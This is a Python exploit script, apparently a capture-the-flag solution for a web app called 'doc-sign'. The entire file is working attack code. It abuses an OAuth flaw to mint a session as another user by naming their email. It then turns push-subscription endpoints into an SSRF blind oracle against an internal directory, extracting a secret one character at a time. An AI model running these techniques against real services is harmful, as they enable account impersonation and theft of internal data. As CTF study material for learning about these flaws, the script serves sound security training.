#!/usr/bin/env python3
"""
doc-sign exploit.

Two bugs are chained:

  1. Broken OAuth session binding.
     POST /api/session only checks that *some* OAuth login completed (the
     `login_ok` HMAC ticket) and then trusts the `email` field in the body.
     So we log in through the IdP as the low-privileged employee
     `daniel.keller` (fixed password `daniel-pass`), obtain a `login_ok`
     ticket, and then POST `clara.nowak@acme.example` to mint a session for
     the `team_leader` Clara Nowak.

  2. Push subscription endpoint as an SSRF / blind oracle.
     An `employee` may register push subscriptions with an arbitrary HTTPS
     `endpoint`. A `team_leader` may upload a document addressed to that
     employee, which synchronously fires a web-push to every one of the
     recipient's subscription endpoints. The endpoint is attacker chosen, so
     we point it at the internal employee-directory:

         https://localhost:9000/employees?phone=<prefix>

     The directory answers 200 when some employee's phone *starts with*
     <prefix> and 404 otherwise (String#startsWith, case sensitive, no
     wildcards). web-push treats 2xx as success and non-2xx as a failure:

         prefix matches  -> directory 200 -> push ok      -> upload 201
         prefix no match -> directory 404 -> push failure -> upload 502

     That 201/502 split is our per-character boolean oracle. The flag is
     seeded as the phone of employee "Grace Kim", so we extract it prefix by
     prefix starting from the known "WPCTF{".

Two sessions are required because the two capabilities live in different
roles: the *employee* owns the subscription (SSRF endpoint), the
*team_leader* performs the upload that triggers the push.
"""

import os
import re
import sys
import string
import base64
import argparse
import requests
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization

EMPLOYEE_SUB = "daniel.keller"
EMPLOYEE_PASS = "daniel-pass"
EMPLOYEE_EMAIL = "daniel.keller@acme.example"
TEAM_LEADER_EMAIL = "clara.nowak@acme.example"

# Directory endpoint used as the blind oracle. web-push preserves the full
# URL (including the query string) and POSTs to it.
ORACLE = "https://localhost:9000/employees?phone="

# Candidate characters for each flag position. Flags here use this alphabet.
ALPHABET = string.ascii_letters + string.digits + "_!?.-{}"
FLAG_END = "}"


def login(base: str, sub: str, password: str, assume_email: str, verify: bool = True) -> requests.Session:
    """Drive the OAuth code+PKCE flow as `sub`, then exploit bug #1 to bind the
    resulting session to `assume_email` (any known account)."""
    s = requests.Session()
    s.verify = verify

    # /api/auth/login -> 302 to /idp/authorize (sets the oauth_tx cookie).
    r = s.get(f"{base}/api/auth/login", allow_redirects=False)
    r = s.get(f"{base}{r.headers['location']}", allow_redirects=False)

    # Replay the IdP login form with our credentials.
    fields = dict(re.findall(r'name="(\w+)" value="([^"]*)"', r.text))
    fields["username"] = sub
    fields["password"] = password
    r = s.post(f"{base}/idp/authorize", data=fields, allow_redirects=False)

    # Follow the callback so doc-sign exchanges the code and sets `login_ok`.
    s.get(f"{base}{r.headers['location']}", allow_redirects=False)

    # Bug #1: trusted email -> session for whatever account we name.
    r = s.post(f"{base}/api/session", json={"email": assume_email})
    r.raise_for_status()
    role = r.json()["user"]["role"]
    print(f"[+] session as {assume_email} (role={role})")
    return s


def make_push_keys() -> dict:
    """A valid P-256 public point (65 bytes, 0x04 prefix) + 16-byte auth secret.
    The key must be a real curve point or web-push aborts during payload
    encryption *before* ever reaching the SSRF target."""
    priv = ec.generate_private_key(ec.SECP256R1())
    pub = priv.public_key().public_bytes(
        serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint
    )
    return {
        "p256dh": base64.urlsafe_b64encode(pub).rstrip(b"=").decode(),
        "auth": base64.urlsafe_b64encode(os.urandom(16)).rstrip(b"=").decode(),
    }


class Oracle:
    def __init__(self, base: str, emp: requests.Session, lead: requests.Session, keys: dict):
        self.base = base
        self.emp = emp
        self.lead = lead
        self.keys = keys
        self.queries = 0

    def matches(self, prefix: str) -> bool:
        """True iff some employee's phone startsWith(prefix)."""
        self.queries += 1
        endpoint = ORACLE + prefix

        # employee binds the SSRF endpoint to itself ...
        self.emp.post(
            f"{self.base}/subscriptions",
            json={"endpoint": endpoint, "keys": self.keys},
        )
        # ... team_leader uploads a doc addressed to the employee, which fires
        # the push synchronously. 201 => push accepted (oracle 200 => match).
        r = self.lead.post(
            f"{self.base}/api/documents?filename=probe.bin&recipient={EMPLOYEE_SUB}",
            data=b"x",
            headers={"Content-Type": "application/octet-stream"},
        )
        hit = r.status_code == 201

        # A 404 from the oracle makes web-push drop the subscription; clean up
        # unconditionally so we never hit the 10-subscription cap.
        self.emp.delete(f"{self.base}/subscriptions", json={"endpoint": endpoint})
        return hit


def main() -> None:
    parser = argparse.ArgumentParser(
        description="doc-sign exploit: OAuth session confusion + push-SSRF blind oracle flag exfil."
    )
    parser.add_argument(
        "target",
        help="Base URL of the target (e.g. https://172.17.0.2:8080).",
    )
    parser.add_argument(
        "-k",
        "--insecure",
        action="store_true",
        help="Do not verify the server's TLS certificate (allow self-signed). "
        "Auto-enabled for https:// targets.",
    )
    args = parser.parse_args()
    base = args.target.rstrip("/")

    # https targets use a build-time self-signed cert absent from the local
    # trust store, so verification is disabled for them by default.
    verify = not (args.insecure or base.lower().startswith("https://"))
    if not verify:
        import urllib3

        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
        print("[*] TLS verification disabled (accepting self-signed cert)")

    print(f"[*] target {base}")
    emp = login(base, EMPLOYEE_SUB, EMPLOYEE_PASS, EMPLOYEE_EMAIL, verify=verify)
    lead = login(base, EMPLOYEE_SUB, EMPLOYEE_PASS, TEAM_LEADER_EMAIL, verify=verify)

    oracle = Oracle(base, emp, lead, make_push_keys())

    # Sanity check: the known flag prefix must match.
    known = "WPCTF{"
    if not oracle.matches(known):
        print("[!] oracle sanity check failed: 'WPCTF{' did not match")
        sys.exit(1)

    print(f"[+] extracting flag (starting from {known!r})")
    sys.stdout.write(known)
    sys.stdout.flush()

    flag = known
    while not flag.endswith(FLAG_END):
        for c in ALPHABET:
            if oracle.matches(flag + c):
                flag += c
                sys.stdout.write(c)
                sys.stdout.flush()
                break
        else:
            print("\n[!] no candidate matched; stopping")
            break
        if len(flag) > 200:
            print("\n[!] runaway length; stopping")
            break

    print(f"\n[+] FLAG: {flag}")
    print(f"[*] oracle queries: {oracle.queries}")


if __name__ == "__main__":
    main()
